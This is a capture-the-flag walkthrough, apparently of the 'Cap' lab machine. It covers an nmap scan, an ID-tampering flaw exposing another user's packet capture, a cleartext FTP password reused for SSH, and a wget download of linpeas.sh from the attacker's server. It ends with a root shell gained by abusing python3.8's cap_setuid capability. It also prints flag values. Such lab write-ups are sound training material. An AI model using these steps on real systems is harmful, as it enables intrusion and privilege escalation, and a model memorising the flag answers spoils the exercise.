Cap Machine

**How many TCP ports are open?**
```
$ sudo nmap 10.129.5.85
Starting Nmap 7.95 ( https://nmap.org ) at 2026-05-27 08:46 EDT
Nmap scan report for 10.129.5.85
Host is up (0.0096s latency).
Not shown: 997 closed tcp ports (reset)
PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http
```

**After running a "Security Snapshot", the browser is redirected to a path of the format /[something]/[id], where [id] represents the id number of the scan. What is the [something]?**

Visit page from Firefox

<img width="1911" height="856" alt="immagine" src="https://github.com/user-attachments/assets/9821048d-fe1d-45c6-a926-a5f71487f406" />

Going in Security Snapshot, the URL changes to ```http://10.129.5.85/data/1```

**Are you able to get to other users' scans?**

We can change the id value on the URL, going to id=2 or more, we end up in the Homepage, changing the id to 0 we got to another user's scans

<img width="1913" height="770" alt="immagine" src="https://github.com/user-attachments/assets/8c48909c-0748-49d4-9267-9aadb6ac4893" />

**What is the ID of the PCAP file that contains sensative data?**

Again, the ID is 0

**Which application layer protocol in the pcap file can the sensetive data be found in?**

<img width="1854" height="119" alt="immagine" src="https://github.com/user-attachments/assets/d95e1efa-b44c-4c85-be69-f32373785655" />

Loading the Pcap file in Wireshark, ordering by protocol, we find that the user nathan logged in FTP using the password Buck3tH4TF0RM3!

**We've managed to collect nathan's FTP password. On what other service does this password work?**

The user password combination works for SSH login

```
$ ssh nathan@10.129.5.85
The authenticity of host '10.129.5.85 (10.129.5.85)' can't be established.
ED25519 key fingerprint is SHA256:UDhIJpylePItP3qjtVVU+GnSyAZSr+mZKHzRoKcmLUI.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.129.5.85' (ED25519) to the list of known hosts.
nathan@10.129.5.85's password: 
Welcome to Ubuntu 20.04.2 LTS (GNU/Linux 5.4.0-80-generic x86_64)

...SNIP...

Last login: Thu May 27 11:21:27 2021 from 10.10.14.7
nathan@cap:~$
```

**Submit the flag located in the nathan user's home directory.**

```
$ cat /home/nathan/user.txt
e8aa3ebec50df2dc46fa3d0fb6c5ad3b
```

**What is the full path to the binary on this machine has special capabilities that can be abused to obtain root privileges?**

Download Linpeas.sh on Pwnbox and downloading it using the python HTTP server on the target machine
```
$ python -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
10.129.5.85 - - [27/May/2026 09:09:58] "GET /linpeas.sh HTTP/1.1" 200 -
```

```
$ wget http://10.10.15.94:8000/linpeas.sh
--2026-05-27 13:09:58--  http://10.10.15.94:8000/linpeas.sh
Connecting to 10.10.15.94:8000... connected.
HTTP request sent, awaiting response... 200 OK
Length: 1033031 (1009K) [text/x-sh]
Saving to: ‘linpeas.sh’

linpeas.sh          100%[===================>]   1009K  --.-KB/s    in 0.07s   

2026-05-27 13:09:58 (13.8 MB/s) - ‘linpeas.sh’ saved [1033031/10330
$ chmod +x linpeas.sh 
nathan@cap:~$ ./linpeas.sh

...SNIP...
```

We can see that there is Python3.8 (/usr/bin/python3.8) that has cap_setuid capability and cap_net_bid_service.
We can then use the following commands to get a root shell:
```
$ python3.8
Python 3.8.5 (default, Jan 27 2021, 15:41:15) 
[GCC 9.3.0] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> import os
>>> os.setuid(0)
>>> os.system("/bin/bash")
root@cap:~# cat /root/root.txt
5fe2a07b71cffe3be9bc6cccd2606f9b
```
